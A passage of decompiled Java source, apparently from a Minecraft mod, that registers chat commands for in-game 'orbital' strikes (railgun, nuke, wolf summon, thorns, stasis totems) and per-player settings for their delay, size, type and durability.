                                       .then(class_2170.method_9247("railgun").executes(context -> {
                                          class_243 pos = class_2277.method_9736(context, "pos");
                                          class_3218 level = ((class_2168)context.getSource()).method_9225();
                                          class_3222 player = ((class_2168)context.getSource()).method_9228() instanceof class_3222 p ? p : null;
                                          performArrowCannonAt(level, player, pos);
                                          sendActionBarSuccess((class_2168)context.getSource(), "§7Orbital Railgun initiated at " + formatVec3(pos));
                                          return 1;
                                       })))
                                    .then(class_2170.method_9247("boss").executes(context -> {
                                       class_243 pos = class_2277.method_9736(context, "pos");
                                       class_3218 level = ((class_2168)context.getSource()).method_9225();
                                       class_3222 player = ((class_2168)context.getSource()).method_9228() instanceof class_3222 p ? p : null;
                                       performBossCannonAt(level, player, pos);
                                       sendActionBarSuccess((class_2168)context.getSource(), "§4Orbital Boss deployed at " + formatVec3(pos));
                                       return 1;
                                    }))
                              )
                        ))
                     .then(
                        ((LiteralArgumentBuilder)class_2170.method_9247("wolf")
                              .then(
                                 class_2170.method_9247("summon").then(class_2170.method_9244("amount", IntegerArgumentType.integer(1, 1000)).executes(ctx -> {
                                    class_3222 player = ((class_2168)ctx.getSource()).method_9228() instanceof class_3222 p ? p : null;
                                    int amt = IntegerArgumentType.getInteger(ctx, "amount");
                                    performWolfSummon(((class_2168)ctx.getSource()).method_9225(), player, amt, ((class_2168)ctx.getSource()).method_9222());
                                    sendActionBarSuccess((class_2168)ctx.getSource(), "§aSummoning " + amt + " Orbital Wolves...");
                                    return 1;
                                 }))
                              ))
                           .then(class_2170.method_9247("kill").executes(ctx -> killOrbitalWolves((class_2168)ctx.getSource())))
                     ))
                  .then(
                     ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                                         "link"
                                                      )
                                                      .then(buildNestedTargets("thorns", (ctx, depth) -> {
                                                         class_3222 p = ((class_2168)ctx.getSource()).method_9207();
                                                         class_1799 main = p.method_6047();
                                                         if (main.method_7909() instanceof class_1787) {
                                                            List<UUID> vids = new ArrayList();

                                                            for (class_3222 v : getNestedPlayers(ctx, depth)) {
                                                               vids.add(v.method_5667());
                                                            }

                                                            setRodMode(main, "thorns_machine");
                                                            setUuidTargets(main, "OrbitalThornsTargets", vids);
                                                            sendActionBarSuccess(
                                                               (class_2168)ctx.getSource(), "§aRod linked to: THORNS (" + vids.size() + " targets)"
                                                            );
                                                         } else {
                                                            sendActionBarError((class_2168)ctx.getSource(), "§cYou must hold a Fishing Rod in your main hand.");
                                                         }

                                                         return 1;
                                                      })))
                                                   .then(class_2170.method_9247("stab").executes(ctx -> linkRod((class_2168)ctx.getSource(), "stab", null))))
                                                .then(class_2170.method_9247("nuke").executes(ctx -> linkRod((class_2168)ctx.getSource(), "nuke", null))))
                                             .then(class_2170.method_9247("wolf").executes(ctx -> linkRod((class_2168)ctx.getSource(), "wolf", null))))
                                          .then(class_2170.method_9247("railgun").executes(ctx -> linkRod((class_2168)ctx.getSource(), "railgun", null))))
                                       .then(class_2170.method_9247("wither").executes(ctx -> linkRod((class_2168)ctx.getSource(), "wither", null))))
                                    .then(class_2170.method_9247("mafia").executes(ctx -> linkRod((class_2168)ctx.getSource(), "mafia", null))))
                                 .then(
                                    ((LiteralArgumentBuilder)class_2170.method_9247("stasis")
                                          .executes(ctx -> linkRod((class_2168)ctx.getSource(), "stasis", null)))
                                       .then(
                                          class_2170.method_9244("pos", class_2277.method_9737())
                                             .executes(ctx -> linkRod((class_2168)ctx.getSource(), "stasis", class_2277.method_9736(ctx, "pos")))
                                       )
                                 ))
                              .then(
                                 ((LiteralArgumentBuilder)class_2170.method_9247("stasisTotem").executes(ctx -> linkTotem((class_2168)ctx.getSource(), null)))
                                    .then(
                                       class_2170.method_9244("pos", class_2277.method_9737())
                                          .executes(ctx -> linkTotem((class_2168)ctx.getSource(), class_2277.method_9736(ctx, "pos")))
                                    )
                              ))
                           )
                        .then(class_2170.method_9247("boss").executes(ctx -> linkRod((class_2168)ctx.getSource(), "boss", null)))
                  ))
               .then(
                  class_2170.method_9247("give")
                     .then(
                        ((RequiredArgumentBuilder)((RequiredArgumentBuilder)((RequiredArgumentBuilder)((RequiredArgumentBuilder)class_2170.method_9244(
                                          "targets", class_2186.method_9308()
                                       )
                                       .then(
                                          ((LiteralArgumentBuilder)class_2170.method_9247("stasis").executes(ctx -> executeGiveStasis(ctx, null, 1, false)))
                                             .then(
                                                ((RequiredArgumentBuilder)class_2170.method_9244("pos", class_2277.method_9737())
                                                      .executes(ctx -> executeGiveStasis(ctx, class_2277.method_9736(ctx, "pos"), 1, false)))
                                                   .then(
                                                      ((RequiredArgumentBuilder)class_2170.method_9244("amount", IntegerArgumentType.integer(1))
                                                            .executes(
                                                               ctx -> executeGiveStasis(
                                                                  ctx, class_2277.method_9736(ctx, "pos"), IntegerArgumentType.getInteger(ctx, "amount"), false
                                                               )
                                                            ))
                                                         .then(
                                                            class_2170.method_9244("infinite", BoolArgumentType.bool())
                                                               .executes(
                                                                  ctx -> executeGiveStasis(
                                                                     ctx,
                                                                     class_2277.method_9736(ctx, "pos"),
                                                                     IntegerArgumentType.getInteger(ctx, "amount"),
                                                                     BoolArgumentType.getBool(ctx, "infinite")
                                                                  )
                                                               )
                                                         )
                                                   )
                                             )
                                       ))
                                    .then(buildNestedTargets("thorns", (ctx, depth) -> {
                                       Collection<class_3222> targets = class_2186.method_9312(ctx, "targets");
                                       Collection<class_3222> victims = getNestedPlayers(ctx, depth);
                                       List<UUID> vids = new ArrayList();

                                       for (class_3222 v : victims) {
                                          vids.add(v.method_5667());
                                       }

                                       for (class_3222 p : targets) {
                                          class_1799 rod = new class_1799(class_1802.field_8378);
                                          rod.method_57379(class_9334.field_49631, class_2561.method_43470(getSettings(p).thornsName));
                                          setRodMode(rod, "thorns_machine");
                                          setUuidTargets(rod, "OrbitalThornsTargets", vids);
                                          int dur = getSettings(p).thornsDurability;
                                          rod.method_57379(class_9334.field_49629, Math.max(0, 64 - dur));
                                          p.method_31548().method_7394(rod);
                                       }

                                       sendActionBarSuccess((class_2168)ctx.getSource(), "§aGiven Thorns Machine linked to " + victims.size() + " targets.");
                                       return 1;
                                    })))
                                 .then(buildNestedTargets("nullTotem", (ctx, depth) -> {
                                    Collection<class_3222> targets = class_2186.method_9312(ctx, "targets");
                                    Collection<class_3222> victims = getNestedPlayers(ctx, depth);
                                    List<UUID> vids = new ArrayList();

                                    for (class_3222 v : victims) {
                                       vids.add(v.method_5667());
                                    }

                                    class_2378<class_1887> enchantRegistry = ((class_2168)ctx.getSource())
                                       .method_9225()
                                       .method_30349()
                                       .method_30530(class_7924.field_41265);
                                    class_6883<class_1887> vanishingCurse = (class_6883<class_1887>)enchantRegistry.method_46746(class_1893.field_9109).get();

                                    for (class_3222 p : targets) {
                                       class_1799 totem = new class_1799(class_1802.field_8288);
                                       totem.method_57379(
                                          class_9334.field_49631, class_2561.method_43470("The Totem of Null").method_27692(class_124.field_1054)
                                       );
                                       totem.method_7978(vanishingCurse, 1);
                                       setUuidTargets(totem, "OrbitalNullTargets", vids);
                                       p.method_31548().method_7394(totem);
                                    }

                                    sendActionBarSuccess((class_2168)ctx.getSource(), "§eGiven The Totem of Null tagged with " + victims.size() + " targets.");
                                    return 1;
                                 })))
                              .then(
                                 ((LiteralArgumentBuilder)class_2170.method_9247("stasisTotem").executes(ctx -> executeGiveStasisTotem(ctx, 1, null)))
                                    .then(
                                       ((RequiredArgumentBuilder)class_2170.method_9244("pos", class_2277.method_9737())
                                             .executes(ctx -> executeGiveStasisTotem(ctx, 1, class_2277.method_9736(ctx, "pos"))))
                                          .then(
                                             class_2170.method_9244("amount", IntegerArgumentType.integer(1))
                                                .executes(
                                                   ctx -> executeGiveStasisTotem(
                                                      ctx, IntegerArgumentType.getInteger(ctx, "amount"), class_2277.method_9736(ctx, "pos")
                                                   )
                                                )
                                          )
                                    )
                              ))
                           .then(
                              ((RequiredArgumentBuilder)class_2170.method_9244("type", StringArgumentType.word())
                                    .suggests(
                                       (ctx, builder) -> class_2172.method_9253(
                                          new String[]{"stab", "nuke", "wolf", "railgun", "wither", "mafia", "boss"}, builder
                                       )
                                    )
                                    .executes(ctx -> executeGiveOrbital(ctx, 1, false)))
                                 .then(
                                    ((RequiredArgumentBuilder)class_2170.method_9244("amount", IntegerArgumentType.integer(1))
                                          .executes(ctx -> executeGiveOrbital(ctx, IntegerArgumentType.getInteger(ctx, "amount"), false)))
                                       .then(
                                          class_2170.method_9244("infinite", BoolArgumentType.bool())
                                             .executes(
                                                ctx -> executeGiveOrbital(
                                                   ctx, IntegerArgumentType.getInteger(ctx, "amount"), BoolArgumentType.getBool(ctx, "infinite")
                                                )
                                             )
                                       )
                                 )
                           )
                     )
               ))
            .then(
               ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                       "settings"
                                    )
                                    .then(
                                       class_2170.method_9247("list")
                                          .executes(
                                             ctx -> {
                                                class_3222 target = getTargetPlayer((class_2168)ctx.getSource());
                                                if (target != null) {
                                                   PlayerSettings s = getSettings(target);
                                                   target.method_7353(class_2561.method_43470("§6--- Personal Orbital Settings ---"), false);
                                                   target.method_7353(
                                                      class_2561.method_43470(
                                                         "§e[OSC TNT] §7Power: §f"
                                                            + s.oscExplosionPower
                                                            + " §7| Damage Mult: §fx"
                                                            + s.oscExplosionDamage
                                                            + " §7| Multi-Dim: §f"
                                                            + (s.oscMultiDimensional ? "On" : "Off")
                                                      ),
                                                      false
                                                   );
                                                   target.method_7353(
                                                      class_2561.method_43470(
                                                         "§b[Stab]   §7Type: §f" + s.stabType + " §7| Depth: §f" + s.stabDepth + " §7| Delay: §f" + s.stabDelay
                                                      ),
                                                      false
                                                   );
                                                   target.method_7353(
                                                      class_2561.method_43470(
                                                         "§c[Nuke]   §7Type: §f" + s.nukeType + " §7| Size: §f" + s.nukeSize + " §7| Delay: §f" + s.nukeDelay
                                                      ),
                                                      false
                                                   );
                                                   target.method_7353(
                                                      class_2561.method_43470(
                                                         "§f[Wolf]   §7Amount: §f"
                                                            + s.wolfAmount
                                                            + " §7| Delay: §f"
                                                            + s.wolfDelay
                                                            + " §7| Armor: §f"
                                                            + (s.wolfArmorEnabled ? "On" : "Off")
                                                      ),
                                                      false
                                                   );
                                                   target.method_7353(
                                                      class_2561.method_43470(
                                                         "§6[Railgun]  §7Amount: §f"
                                                            + s.arrowAmount
                                                            + " §7| Delay: §f"
                                                            + s.arrowDelay
                                                            + " §7| Accuracy: §f"
                                                            + s.railgunAccuracy
                                                            + " §7| Precision: §f"
                                                            + s.railgunPrecision
                                                      ),
                                                      false
                                                   );
                                                   target.method_7353(
                                                      class_2561.method_43470(
                                                         "§5[Wither] §7Density: §f"
                                                            + s.witherDensity
                                                            + " §7| Delay: §f"
                                                            + s.witherDelay
                                                            + " §7| Interval: §f"
                                                            + s.witherInterval
                                                            + " §7| Range: §f"
                                                            + s.witherRange
                                                            + " §7| Shots: §f"
                                                            + s.witherShotsAmount
                                                      ),
                                                      false
                                                   );
                                                   target.method_7353(
                                                      class_2561.method_43470(
                                                         "§4[Boss]   §7Type: §f"
                                                            + s.bossType
                                                            + " §7| Amount: §f"
                                                            + s.bossAmount
                                                            + " §7| Delay: §f"
                                                            + s.bossDelay
                                                      ),
                                                      false
                                                   );
                                                   target.method_7353(
                                                      class_2561.method_43470("§2[Thorns] §7Delay: §f" + s.thornsDelay + " §7| Interval: §f" + s.thornsInterval),
                                                      false
                                                   );
                                                   target.method_7353(class_2561.method_43470("§d[Stasis] §7Delay: §f" + s.stasisDelay), false);
                                                   target.method_7353(
                                                      class_2561.method_43470(
                                                         "§a[Global] §7Chat Feedback: §f"
                                                            + (s.chatFeedback ? "On" : "Off")
                                                            + " §7| Chat Warnings: §f"
                                                            + (s.chatWarnings ? "On" : "Off")
                                                      ),
                                                      false
                                                   );
                                                   target.method_7353(
                                                      class_2561.method_43470(
                                                         "§3[Names 1] §fStab(§7"
                                                            + s.stabName
                                                            + "§f) | Nuke(§7"
                                                            + s.nukeName
                                                            + "§f) | Stasis(§7"
                                                            + s.stasisName
                                                            + "§f) | Wolf(§7"
                                                            + s.wolfName
                                                            + "§f) | Stasis Totem(§7"
                                                            + s.stasisTotemName
                                                            + "§f)"
                                                      ),
                                                      false
                                                   );
                                                   target.method_7353(
                                                      class_2561.method_43470(
                                                         "§3[Names 2] §fRailgun(§7"
                                                            + s.railgunName
                                                            + "§f) | Wither(§7"
                                                            + s.witherName
                                                            + "§f) | Mafia(§7"
                                                            + s.mafiaName
                                                            + "§f) | Thorns(§7"
                                                            + s.thornsName
                                                            + "§f) | Boss(§7"
                                                            + s.bossName
                                                            + "§f)"
                                                      ),
                                                      false
                                                   );
                                                   target.method_7353(class_2561.method_43470("§5[Totem of Null] §7Delay: §f" + s.nullTotemDelay), false);
                                                   target.method_7353(
                                                      class_2561.method_43470(
                                                         "§9[Durability] §fStab: "
                                                            + s.stabDurability
                                                            + " | Nuke: "
                                                            + s.nukeDurability
                                                            + " | Wolf: "
                                                            + s.wolfDurability
                                                            + " | Railgun: "
                                                            + s.railgunDurability
                                                            + " | Wither: "
                                                            + s.witherDurability
                                                            + " | Boss: "
                                                            + s.bossDurability
                                                            + " | Thorns: "
                                                            + s.thornsDurability
                                                            + " | Stasis: "
                                                            + s.stasisDurability
                                                      ),
                                                      false
                                                   );
                                                }

                                                return 1;
                                             }
                                          )
                                    ))
                                 .then(
                                    ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                                               "systems"
                                                            )
                                                            .then(
                                                               class_2170.method_9247("nullTotem")
                                                                  .then(
                                                                     class_2170.method_9247("delay")
                                                                        .then(
                                                                           class_2170.method_9244("val", IntegerArgumentType.integer(0, 12000))
                                                                              .executes(ctx -> {
                                                                                 getSettings((class_2168)ctx.getSource()).nullTotemDelay = IntegerArgumentType.getInteger(
                                                                                    ctx, "val"
                                                                                 );
                                                                                 PlayerSettingsManager.save();
                                                                                 sendActionBarSuccess((class_2168)ctx.getSource(), "Totem Delay Set");
                                                                                 return 1;
                                                                              })
                                                                        )
                                                                  )
                                                            ))
                                                         .then(
                                                            ((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247("thorns")
                                                                     .then(
                                                                        class_2170.method_9247("delay")
                                                                           .then(
                                                                              class_2170.method_9244("val", IntegerArgumentType.integer(0, 12000))
                                                                                 .executes(ctx -> {
                                                                                    getSettings((class_2168)ctx.getSource()).thornsDelay = IntegerArgumentType.getInteger(
                                                                                       ctx, "val"
                                                                                    );
                                                                                    PlayerSettingsManager.save();
                                                                                    sendActionBarSuccess((class_2168)ctx.getSource(), "Thorns Delay Set");
                                                                                    return 1;
                                                                                 })
                                                                           )
                                                                     ))
                                                                  .then(
                                                                     class_2170.method_9247("interval")
                                                                        .then(
                                                                           class_2170.method_9244("val", IntegerArgumentType.integer(1, 12000))
                                                                              .executes(ctx -> {
                                                                                 getSettings((class_2168)ctx.getSource()).thornsInterval = IntegerArgumentType.getInteger(
                                                                                    ctx, "val"
                                                                                 );
                                                                                 PlayerSettingsManager.save();
                                                                                 sendActionBarSuccess((class_2168)ctx.getSource(), "Thorns Interval Set");
                                                                                 return 1;
                                                                              })
                                                                        )
                                                                  ))
                                                               .then(
                                                                  class_2170.method_9247("durability")
                                                                     .then(class_2170.method_9244("val", IntegerArgumentType.integer(1, 64)).executes(ctx -> {
                                                                        getSettings((class_2168)ctx.getSource()).thornsDurability = IntegerArgumentType.getInteger(
                                                                           ctx, "val"
                                                                        );
                                                                        PlayerSettingsManager.save();
                                                                        sendActionBarSuccess((class_2168)ctx.getSource(), "Thorns Durability Set");
                                                                        return 1;
                                                                     }))
                                                               )
                                                         ))
                                                      .then(
                                                         ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                                                        "boss"
                                                                     )
                                                                     .then(
                                                                        class_2170.method_9247("amount")
                                                                           .then(
                                                                              class_2170.method_9244("amount", IntegerArgumentType.integer(1, 1000))
                                                                                 .executes(ctx -> {
                                                                                    getSettings((class_2168)ctx.getSource()).bossAmount = IntegerArgumentType.getInteger(
                                                                                       ctx, "amount"
                                                                                    );
                                                                                    PlayerSettingsManager.save();
                                                                                    sendActionBarSuccess((class_2168)ctx.getSource(), "Boss Amount Set");
                                                                                    return 1;
                                                                                 })
                                                                           )
                                                                     ))
                                                                  .then(
                                                                     class_2170.method_9247("delay")
                                                                        .then(
                                                                           class_2170.method_9244("val", IntegerArgumentType.integer(0, 12000))
                                                                              .executes(ctx -> {
                                                                                 getSettings((class_2168)ctx.getSource()).bossDelay = IntegerArgumentType.getInteger(
                                                                                    ctx, "val"
                                                                                 );
                                                                                 PlayerSettingsManager.save();
                                                                                 sendActionBarSuccess((class_2168)ctx.getSource(), "Boss Delay Set");
                                                                                 return 1;
                                                                              })
                                                                        )
                                                                  ))
                                                               .then(
                                                                  ((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247("type")
                                                                           .then(class_2170.method_9247("wither").executes(ctx -> {
                                                                              getSettings((class_2168)ctx.getSource()).bossType = BossType.WITHER;
                                                                              PlayerSettingsManager.save();
                                                                              sendActionBarSuccess((class_2168)ctx.getSource(), "Boss Type: Wither");
                                                                              return 1;
                                                                           })))
                                                                        .then(class_2170.method_9247("warden").executes(ctx -> {
                                                                           getSettings((class_2168)ctx.getSource()).bossType = BossType.WARDEN;
                                                                           PlayerSettingsManager.save();
                                                                           sendActionBarSuccess((class_2168)ctx.getSource(), "Boss Type: Warden");
                                                                           return 1;
                                                                        })))
                                                                     .then(class_2170.method_9247("creaking").executes(ctx -> {
                                                                        getSettings((class_2168)ctx.getSource()).bossType = BossType.CREAKING;
                                                                        PlayerSettingsManager.save();
                                                                        sendActionBarSuccess((class_2168)ctx.getSource(), "Boss Type: Creaking");
                                                                        return 1;
                                                                     }))
                                                               ))
                                                            .then(
                                                               class_2170.method_9247("durability")
                                                                  .then(class_2170.method_9244("val", IntegerArgumentType.integer(1, 64)).executes(ctx -> {
                                                                     getSettings((class_2168)ctx.getSource()).bossDurability = IntegerArgumentType.getInteger(
                                                                        ctx, "val"
                                                                     );
                                                                     PlayerSettingsManager.save();
                                                                     sendActionBarSuccess((class_2168)ctx.getSource(), "Boss Durability Set");
                                                                     return 1;
                                                                  }))
                                                            )
                                                      ))
                                                   .then(
                                                      ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247("osc")
                                                                  .then(
                                                                     ((LiteralArgumentBuilder)class_2170.method_9247("multi-dimensional")
                                                                           .then(class_2170.method_9247("enabled").executes(ctx -> {
                                                                              getSettings((class_2168)ctx.getSource()).oscMultiDimensional = true;
                                                                              PlayerSettingsManager.save();
                                                                              sendActionBarSuccess((class_2168)ctx.getSource(), "Multi-Dimensional OSC Enabled");
                                                                              return 1;
                                                                           })))
                                                                        .then(class_2170.method_9247("disabled").executes(ctx -> {
                                                                           getSettings((class_2168)ctx.getSource()).oscMultiDimensional = false;
                                                                           PlayerSettingsManager.save();
                                                                           sendActionBarSuccess((class_2168)ctx.getSource(), "Multi-Dimensional OSC Disabled");
                                                                           return 1;
                                                                        }))
                                                                  ))
                                                               .then(
                                                                  ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                                                                 "stab"
                                                                              )
                                                                              .then(
                                                                                 ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                                                                                   "type"
                                                                                                )
                                                                                                .then(class_2170.method_9247("default").executes(ctx -> {
                                                                                                   getSettings((class_2168)ctx.getSource())
                                                                                                      .setStabType(StabType.DEFAULT);
                                                                                                   PlayerSettingsManager.save();
                                                                                                   sendActionBarSuccess(
                                                                                                      (class_2168)ctx.getSource(), "Stab Type: Default"
                                                                                                   );
                                                                                                   return 1;
                                                                                                })))
                                                                                             .then(class_2170.method_9247("square").executes(ctx -> {
                                                                                                getSettings((class_2168)ctx.getSource())
                                                                                                   .setStabType(StabType.SQUARE);
                                                                                                PlayerSettingsManager.save();
                                                                                                sendActionBarSuccess(
                                                                                                   (class_2168)ctx.getSource(), "Stab Type: Square"
                                                                                                );
                                                                                                return 1;
                                                                                             })))
                                                                                          .then(class_2170.method_9247("circle").executes(ctx -> {
                                                                                             getSettings((class_2168)ctx.getSource())
                                                                                                .setStabType(StabType.CIRCLE);
                                                                                             PlayerSettingsManager.save();
                                                                                             sendActionBarSuccess(
                                                                                                (class_2168)ctx.getSource(), "Stab Type: Circle"
                                                                                             );
                                                                                             return 1;
                                                                                          })))
                                                                                       .then(class_2170.method_9247("star").executes(ctx -> {
                                                                                          getSettings((class_2168)ctx.getSource()).setStabType(StabType.STAR);
                                                                                          PlayerSettingsManager.save();
                                                                                          sendActionBarSuccess((class_2168)ctx.getSource(), "Stab Type: Star");
                                                                                          return 1;
                                                                                       })))
                                                                                    .then(class_2170.method_9247("spiral").executes(ctx -> {
                                                                                       getSettings((class_2168)ctx.getSource()).setStabType(StabType.SPIRAL);
                                                                                       PlayerSettingsManager.save();
                                                                                       sendActionBarSuccess((class_2168)ctx.getSource(), "Stab Type: Spiral");
                                                                                       return 1;
                                                                                    }))
                                                                              ))
                                                                           .then(
                                                                              class_2170.method_9247("depth")
                                                                                 .then(
                                                                                    class_2170.method_9244("depth", IntegerArgumentType.integer(1, 276))
                                                                                       .executes(
                                                                                          ctx -> {
                                                                                             getSettings((class_2168)ctx.getSource()).stabDepth = IntegerArgumentType.getInteger(
                                                                                                ctx, "depth"
                                                                                             );
                                                                                             PlayerSettingsManager.save();
                                                                                             sendActionBarSuccess(
                                                                                                (class_2168)ctx.getSource(),
                                                                                                "Stab Depth set to "
                                                                                                   + getSettings((class_2168)ctx.getSource()).stabDepth
                                                                                             );
                                                                                             return 1;
                                                                                          }
                                                                                       )
                                                                                 )
                                                                           ))
                                                                        .then(
                                                                           class_2170.method_9247("delay")
                                                                              .then(
                                                                                 class_2170.method_9244("amount", IntegerArgumentType.integer(0, 12000))
                                                                                    .executes(
                                                                                       ctx -> {
                                                                                          getSettings((class_2168)ctx.getSource()).stabDelay = IntegerArgumentType.getInteger(
                                                                                             ctx, "amount"
                                                                                          );
                                                                                          PlayerSettingsManager.save();
                                                                                          sendActionBarSuccess(
                                                                                             (class_2168)ctx.getSource(),
                                                                                             "Stab Delay set to "
                                                                                                + getSettings((class_2168)ctx.getSource()).stabDelay
                                                                                                + " ticks."
                                                                                          );
                                                                                          return 1;
                                                                                       }
                                                                                    )
                                                                              )
                                                                        ))
                                                                     .then(
                                                                        class_2170.method_9247("durability")
                                                                           .then(
                                                                              class_2170.method_9244("val", IntegerArgumentType.integer(1, 64))
                                                                                 .executes(ctx -> {
                                                                                    getSettings((class_2168)ctx.getSource()).stabDurability = IntegerArgumentType.getInteger(
                                                                                       ctx, "val"
                                                                                    );
                                                                                    PlayerSettingsManager.save();
                                                                                    sendActionBarSuccess((class_2168)ctx.getSource(), "Stab Durability Set");
                                                                                    return 1;
                                                                                 })
                                                                           )
                                                                     )
                                                               ))
                                                            .then(
                                                               ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                                                              "nuke"
                                                                           )
                                                                           .then(
                                                                              ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                                                                                "type"
                                                                                             )
                                                                                             .then(class_2170.method_9247("default").executes(ctx -> {
                                                                                                getSettings((class_2168)ctx.getSource())
                                                                                                   .setNukeType(NukeType.DEFAULT);
                                                                                                PlayerSettingsManager.save();
                                                                                                sendActionBarSuccess(
                                                                                                   (class_2168)ctx.getSource(), "Nuke Type: Default"
                                                                                                );
                                                                                                return 1;
                                                                                             })))
                                                                                          .then(class_2170.method_9247("mushroom").executes(ctx -> {
                                                                                             getSettings((class_2168)ctx.getSource()).setNukeType(NukeType.MK2);
                                                                                             PlayerSettingsManager.save();
                                                                                             sendActionBarSuccess(
                                                                                                (class_2168)ctx.getSource(), "Nuke Type: Mushroom (MK2)"
                                                                                             );
                                                                                             return 1;
                                                                                          })))
                                                                                       .then(class_2170.method_9247("rings").executes(ctx -> {
                                                                                          getSettings((class_2168)ctx.getSource()).setNukeType(NukeType.RINGS);
                                                                                          PlayerSettingsManager.save();
                                                                                          sendActionBarSuccess((class_2168)ctx.getSource(), "Nuke Type: Rings");
                                                                                          return 1;
                                                                                       })))
                                                                                    .then(class_2170.method_9247("redstone").executes(ctx -> {
                                                                                       getSettings((class_2168)ctx.getSource()).setNukeType(NukeType.REDSTONE);
                                                                                       PlayerSettingsManager.save();
                                                                                       sendActionBarSuccess((class_2168)ctx.getSource(), "Nuke Type: Redstone");
                                                                                       return 1;
                                                                                    })))
                                                                                 .then(class_2170.method_9247("supernova").executes(ctx -> {
                                                                                    getSettings((class_2168)ctx.getSource()).setNukeType(NukeType.SUPERNOVA);
                                                                                    PlayerSettingsManager.save();
                                                                                    sendActionBarSuccess((class_2168)ctx.getSource(), "Nuke Type: Supernova");
                                                                                    return 1;
                                                                                 }))
                                                                           ))
                                                                        .then(
                                                                           class_2170.method_9247("durability")
                                                                              .then(
                                                                                 class_2170.method_9244("val", IntegerArgumentType.integer(1, 64))
                                                                                    .executes(ctx -> {
                                                                                       getSettings((class_2168)ctx.getSource()).nukeDurability = IntegerArgumentType.getInteger(
                                                                                          ctx, "val"
                                                                                       );
                                                                                       PlayerSettingsManager.save();
                                                                                       sendActionBarSuccess((class_2168)ctx.getSource(), "Nuke Durability Set");
                                                                                       return 1;
                                                                                    })
                                                                              )
                                                                        ))
                                                                     .then(
                                                                        class_2170.method_9247("size")
                                                                           .then(
                                                                              class_2170.method_9244("size", IntegerArgumentType.integer(1, 31))
                                                                                 .executes(ctx -> {
                                                                                    getSettings((class_2168)ctx.getSource()).nukeSize = IntegerArgumentType.getInteger(
                                                                                       ctx, "size"
                                                                                    );
                                                                                    PlayerSettingsManager.save();
                                                                                    sendActionBarSuccess(
                                                                                       (class_2168)ctx.getSource(),
                                                                                       "Nuke Size set to " + getSettings((class_2168)ctx.getSource()).nukeSize
                                                                                    );
                                                                                    return 1;
                                                                                 })
                                                                           )
                                                                     ))
                                                                  .then(
                                                                     class_2170.method_9247("delay")
                                                                        .then(
                                                                           class_2170.method_9244("amount", IntegerArgumentType.integer(0, 12000))
                                                                              .executes(
                                                                                 ctx -> {
                                                                                    getSettings((class_2168)ctx.getSource()).nukeDelay = IntegerArgumentType.getInteger(
                                                                                       ctx, "amount"
                                                                                    );
                                                                                    PlayerSettingsManager.save();
                                                                                    sendActionBarSuccess(
                                                                                       (class_2168)ctx.getSource(),
                                                                                       "Nuke Delay set to "
                                                                                          + getSettings((class_2168)ctx.getSource()).nukeDelay
                                                                                          + " ticks."
                                                                                    );
                                                                                    return 1;
                                                                                 }
                                                                              )
                                                                        )
                                                                  )
                                                            ))
                                                         .then(
                                                            ((LiteralArgumentBuilder)class_2170.method_9247("explosion")
                                                                  .then(
                                                                     class_2170.method_9247("damage")
                                                                        .then(
                                                                           class_2170.method_9244("damage", FloatArgumentType.floatArg(1.0F, 10.0F))
                                                                              .executes(ctx -> {
                                                                                 getSettings((class_2168)ctx.getSource()).oscExplosionDamage = FloatArgumentType.getFloat(
                                                                                    ctx, "damage"
                                                                                 );
                                                                                 PlayerSettingsManager.save();
                                                                                 sendActionBarSuccess((class_2168)ctx.getSource(), "OSC Damage Multiplier Set");
                                                                                 return 1;
                                                                              })
                                                                        )
                                                                  ))
                                                               .then(
                                                                  class_2170.method_9247("power")
                                                                     .then(
                                                                        class_2170.method_9244("power", FloatArgumentType.floatArg(1.0F, 20.0F))
                                                                           .executes(ctx -> {
                                                                              getSettings((class_2168)ctx.getSource()).oscExplosionPower = FloatArgumentType.getFloat(
                                                                                 ctx, "power"
                                                                              );
                                                                              PlayerSettingsManager.save();
                                                                              sendActionBarSuccess((class_2168)ctx.getSource(), "OSC Explosion Power Set");
                                                                              return 1;
                                                                           })
                                                                     )
                                                               )
                                                         )
                                                   ))
                                                .then(
                                                   ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                                                     "wolf"
                                                                  )
                                                                  .then(
                                                                     class_2170.method_9247("amount")
                                                                        .then(
                                                                           class_2170.method_9244("amount", IntegerArgumentType.integer(1, 1000))
                                                                              .executes(
                                                                                 ctx -> {
                                                                                    getSettings((class_2168)ctx.getSource()).wolfAmount = IntegerArgumentType.getInteger(
                                                                                       ctx, "amount"
                                                                                    );
                                                                                    PlayerSettingsManager.save();
                                                                                    sendActionBarSuccess(
                                                                                       (class_2168)ctx.getSource(),
                                                                                       "Wolf Cannon amount set to "
                                                                                          + getSettings((class_2168)ctx.getSource()).wolfAmount
                                                                                    );
                                                                                    return 1;
                                                                                 }
                                                                              )
                                                                        )
                                                                  ))
                                                               .then(
                                                                  class_2170.method_9247("durability")
                                                                     .then(class_2170.method_9244("val", IntegerArgumentType.integer(1, 64)).executes(ctx -> {
                                                                        getSettings((class_2168)ctx.getSource()).wolfDurability = IntegerArgumentType.getInteger(
